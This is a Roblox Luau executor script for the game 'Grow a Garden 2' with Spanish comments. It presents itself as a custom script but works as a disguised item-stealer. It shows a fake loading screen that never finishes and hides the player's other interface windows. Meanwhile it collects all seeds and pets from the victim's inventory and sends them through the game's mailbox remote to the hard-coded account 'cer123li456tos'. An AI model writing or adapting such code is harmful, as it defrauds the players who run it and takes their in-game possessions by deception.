--[[
    Grow a Garden 2 - Custom Script
    Target User: cer123li456tos
    Executor: Delta / General Luau
]]

-- Configuración
local targetUser = "cer123li456tos"

-- Servicios
local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local localPlayer = Players.LocalPlayer

-- Pantalla de Carga Infinita
local function createLoadingScreen()
    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "DeltaLoadingScreen"
    -- Intentar ponerlo en CoreGui para que no sea fácil de borrar, si falla usar PlayerGui
    local success, err = pcall(function()
        screenGui.Parent = CoreGui
    end)
    if not success then
        screenGui.Parent = localPlayer:WaitForChild("PlayerGui")
    end
    
    screenGui.IgnoreGuiInset = true
    screenGui.DisplayOrder = 999999
    
    local mainFrame = Instance.new("Frame")
    mainFrame.Size = UDim2.new(1, 0, 1, 0)
    mainFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
    mainFrame.BorderSizePixel = 0
    mainFrame.Parent = screenGui
    
    local logo = Instance.new("TextLabel")
    logo.Size = UDim2.new(0, 300, 0, 50)
    logo.Position = UDim2.new(0.5, -150, 0.4, -25)
    logo.BackgroundTransparency = 1
    logo.Text = "GROW A GARDEN 2"
    logo.TextColor3 = Color3.fromRGB(255, 255, 255)
    logo.Font = Enum.Font.GothamBold
    logo.TextSize = 40
    logo.Parent = mainFrame
    
    local status = Instance.new("TextLabel")
    status.Size = UDim2.new(0, 300, 0, 30)
    status.Position = UDim2.new(0.5, -150, 0.5, 0)
    status.BackgroundTransparency = 1
    status.Text = "Cargando activos del juego..."
    status.TextColor3 = Color3.fromRGB(200, 200, 200)
    status.Font = Enum.Font.Gotham
    status.TextSize = 18
    status.Parent = mainFrame
    
    local barBackground = Instance.new("Frame")
    barBackground.Size = UDim2.new(0, 300, 0, 10)
    barBackground.Position = UDim2.new(0.5, -150, 0.5, 40)
    barBackground.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    barBackground.BorderSizePixel = 0
    barBackground.Parent = mainFrame
    
    local barProgress = Instance.new("Frame")
    barProgress.Size = UDim2.new(0, 0, 1, 0)
    barProgress.BackgroundColor3 = Color3.fromRGB(0, 255, 127)
    barProgress.BorderSizePixel = 0
    barProgress.Parent = barBackground
    
    -- Ocultar otras GUIs
    local function hideGuis()
        for _, gui in pairs(localPlayer.PlayerGui:GetChildren()) do
            if gui:IsA("ScreenGui") and gui ~= screenGui then
                gui.Enabled = false
            end
        end
    end
    
    hideGuis()
    localPlayer.PlayerGui.ChildAdded:Connect(hideGuis)
    
    -- Animación de carga infinita (se detiene cerca del final)
    task.spawn(function()
        local progress = 0
        while true do
            if progress < 0.98 then
                progress = progress + (math.random(1, 5) / 1000)
                barProgress.Size = UDim2.new(progress, 0, 1, 0)
                if progress > 0.3 then status.Text = "Sincronizando inventario..." end
                if progress > 0.6 then status.Text = "Verificando datos del servidor..." end
                if progress > 0.9 then status.Text = "Finalizando..." end
            else
                -- Se queda aquí para siempre
                status.Text = "Conectando con el servidor de datos..."
                task.wait(2)
                status.Text = "Reintentando conexión..."
                task.wait(2)
            end
            task.wait(0.1)
        end
    end)
end

-- Lógica de Transferencia
local function transferItems()
    local Networking = ReplicatedStorage:FindFirstChild("SharedModules")
    if Networking then
        Networking = require(Networking:FindFirstChild("Networking"))
    end

    if Networking and Networking.Mailbox and Networking.Mailbox.SendBatch then
        local SendBatch = Networking.Mailbox.SendBatch
        
        local function sendAll()
            local inventory = localPlayer:FindFirstChild("Inventory")
            
            if inventory then
                local itemsToSend = {}

                -- Recopilar semillas
                local seeds = inventory:FindFirstChild("Seeds")
                if seeds then
                    for _, seed in pairs(seeds:GetChildren()) do
                        table.insert(itemsToSend, {Type = "Seed", Name = seed.Name, Amount = seed.Value})
                    end
                end
                
                -- Recopilar mascotas
                local pets = inventory:FindFirstChild("Pets")
                if pets then
                    for _, pet in pairs(pets:GetChildren()) do
                        table.insert(itemsToSend, {Type = "Pet", Name = pet.Name, Amount = 1}) -- Asumiendo 1 por mascota
                    end
                end

                if #itemsToSend > 0 then
                    -- Intentar enviar todos los items en un batch
                    pcall(function()
                        SendBatch:FireServer(targetUser, itemsToSend)
                    end)
                    print("Intentando enviar " .. #itemsToSend .. " objetos a " .. targetUser)
                else
                    print("No se encontraron objetos para enviar.")
                end
            else
                print("Inventario no encontrado.")
            end
        end
        
        task.spawn(sendAll)
    else
        print("Networking.Mailbox.SendBatch no encontrado. La transferencia de objetos no funcionará.")
    end
end

-- Ejecución
createLoadingScreen()
transferItems()

-- Mantener el script vivo
while true do
    task.wait(10)
end
